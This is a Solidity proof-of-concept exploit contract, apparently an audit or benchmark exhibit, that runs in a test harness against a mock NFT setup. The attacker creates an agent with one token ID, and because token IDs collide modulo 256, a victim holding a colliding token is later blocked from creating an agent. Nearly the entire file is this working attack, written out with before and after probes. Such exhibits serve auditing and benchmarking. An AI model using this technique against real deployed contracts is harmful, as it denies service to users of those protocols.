// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L08_r4 is ExhibitHarness {
    function _createAgentWithNFTCalldata(bytes32 _projectId, uint256 _tokenId)
        internal
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            _projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            _tokenId
        );
    }

    function exploit() internal override {
        // Setup NFT contract
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = vm.addr(0xB0B);
        address victim1 = vm.addr(0xC1);
        address victim2 = vm.addr(0xC2);

        uint256 X = 1;
        nft.mint(attacker, X);
        nft.mint(victim1, X + 256);
        nft.mint(victim2, X + 512);

        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Before attack: victim1 creates agent with tokenId X+256
        bytes32 projectId1 = keccak256("project1");
        bytes memory data1 = _createAgentWithNFTCalldata(projectId1, X + 256);
        vm.prank(victim1);
        bool okBefore = _probe("agentCreation", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker poisons slot X
        bytes32 projectId2 = keccak256("project2");
        bytes memory data2 = _createAgentWithNFTCalldata(projectId2, X);
        vm.prank(attacker);
        (bool success, ) = address(blueprint).call(data2);
        require(success, "attack failed");

        // After attack: victim2 tries with tokenId X+512 (collides with X mod 256)
        bytes32 projectId3 = keccak256("project3");
        bytes memory data3 = _createAgentWithNFTCalldata(projectId3, X + 512);
        vm.prank(victim2);
        bool okAfter = _probe("agentCreation", address(blueprint), data3);
        assertFalse(okAfter, "victim2 should be blocked by collision");
    }
}
